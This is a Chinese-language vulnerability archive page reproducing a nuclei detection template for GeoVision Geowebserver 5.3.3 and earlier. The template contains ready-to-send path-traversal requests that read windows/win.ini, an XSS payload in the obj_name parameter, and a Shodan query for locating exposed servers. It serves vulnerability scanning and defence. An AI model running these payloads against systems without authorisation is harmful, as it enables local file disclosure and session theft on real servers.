---
title: 'geovision-geowebserver-lfi-xss: GeoVision Geowebserver <= 5.3.3 - Local File Inclusion / Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: geovision
product: GeoVision Geowebserver
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/geovision-geowebserver-lfi-xss.yaml
biupoc_url: https://poc.biu.life/ti/gnA7YqC0GQtTAcZrd8d4quohnocwRPF4F96MIUahmYPUQqIyOL-dOuRSW-iKYj4qDBdQhkx68RSQX6m3W2nMal5sgbL3wsG8jHj_-c1YS7OztyNA8tKsD5HuyiOllzj90TH5ZJc3zWdlRXEwswrUCVHUdb6Y
references:
- https://www.exploit-db.com/exploits/50211
- https://www.vulncheck.com/advisories/geovision-geowebserver-local-file-inclusion
- https://github.com/advisories/GHSA-6m8f-gxf8-jq76
- https://nvd.nist.gov/vuln/detail/CVE-2021-47795
- https://cve.imfht.com/detail/CVE-2021-47795?lang=en
- https://docs.escape.tech/documentation/platform/vulnerabilities/geovision_geowebserver_lfi_xss/
- https://app.opencve.io/cve/?vendor=geovision
- https://stack.watch/product/geovision/
- https://www.geovision.com.tw/cyber_security.php
- https://cve.imfht.com/intel/534405
---

# geovision-geowebserver-lfi-xss: GeoVision Geowebserver <= 5.3.3 - Local File Inclusion / Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gnA7YqC0GQtTAcZrd8d4quohnocwRPF4F96MIUahmYPUQqIyOL-dOuRSW-iKYj4qDBdQhkx68RSQX6m3W2nMal5sgbL3wsG8jHj_-c1YS7OztyNA8tKsD5HuyiOllzj90TH5ZJc3zWdlRXEwswrUCVHUdb6Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：GeoVision Geowebserver
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

GEOVISION GEOWEBSERVER <= 5.3.3 is vulnerable to several XSS, HTML Injection, and Local File Include (LFI) vectors. The application fails to properly sanitize user requests, allowing injection of HTML code and XSS, as well as client-side exploitation, including session theft.

## PoC

```yaml
id: geovision-geowebserver-lfi-xss

info:
  name: GeoVision Geowebserver <= 5.3.3 - Local File Inclusion / Cross-Site Scripting
  author: shamo0
  severity: high
  description: |
    GEOVISION GEOWEBSERVER <= 5.3.3 is vulnerable to several XSS, HTML Injection, and Local File Include (LFI) vectors. The application fails to properly sanitize user requests, allowing injection of HTML code and XSS, as well as client-side exploitation, including session theft.
  reference:
    - https://www.geovision.com.tw/cyber_security.php
    - https://www.exploit-db.com/exploits/50211
  classification:
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 3
    shodan-query: title:"Geowebserver"
  tags: geovision,geowebserver,lfi,xss,vuln

http:
  - raw:
      - |
        GET /Visitor/bin/WebStrings.srf?file=..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fwindows/win.ini&obj_name=<script>alert(document.domain)</script> HTTP/1.1
        Host: {{Hostname}}

      - |
        POST /Visitor/bin/WebStrings.srf?obj_name=win.ini HTTP/1.1
        Host: {{Hostname}}
        Content-Length: 0

      - |
        GET /Visitor//%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fwindows\win.ini HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: or
    matchers:
      - type: dsl
        name: lfi
        dsl:
          - 'contains_all(body, "for 16-bit", "[fonts]", "[extensions]")'
          - 'contains(content_type, "application/octet-stream")'
          - 'status_code == 200'
        condition: and

      - type: dsl
        name: xss
        dsl:
          - 'contains_all(body, "<script>alert(document.domain)</script>={\"AeDebug")'
          - 'contains(content_type, "text/html")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a00473045022100a16b53a625d9b169c6e33b0753fd23872f7577fe7c2541bf3a7599a897ccf27f02207b3b070c513af9c34b0c8e6b720b03434a4a6e2007433f8dc8749dfa905ea47e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_geovision-geowebserver-lfi-xss-geovision-geowebserver-5-3-3-local-file-inclusion-cross-sit.yaml`](../../pocs/2025/2025_geovision-geowebserver-lfi-xss-geovision-geowebserver-5-3-3-local-file-inclusion-cross-sit.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/geovision-geowebserver-lfi-xss.yaml
- https://www.exploit-db.com/exploits/50211
- https://www.vulncheck.com/advisories/geovision-geowebserver-local-file-inclusion
- https://github.com/advisories/GHSA-6m8f-gxf8-jq76
- https://nvd.nist.gov/vuln/detail/CVE-2021-47795
- https://cve.imfht.com/detail/CVE-2021-47795?lang=en
- https://docs.escape.tech/documentation/platform/vulnerabilities/geovision_geowebserver_lfi_xss/
- https://app.opencve.io/cve/?vendor=geovision
- https://stack.watch/product/geovision/
- https://www.geovision.com.tw/cyber_security.php
- https://cve.imfht.com/intel/534405
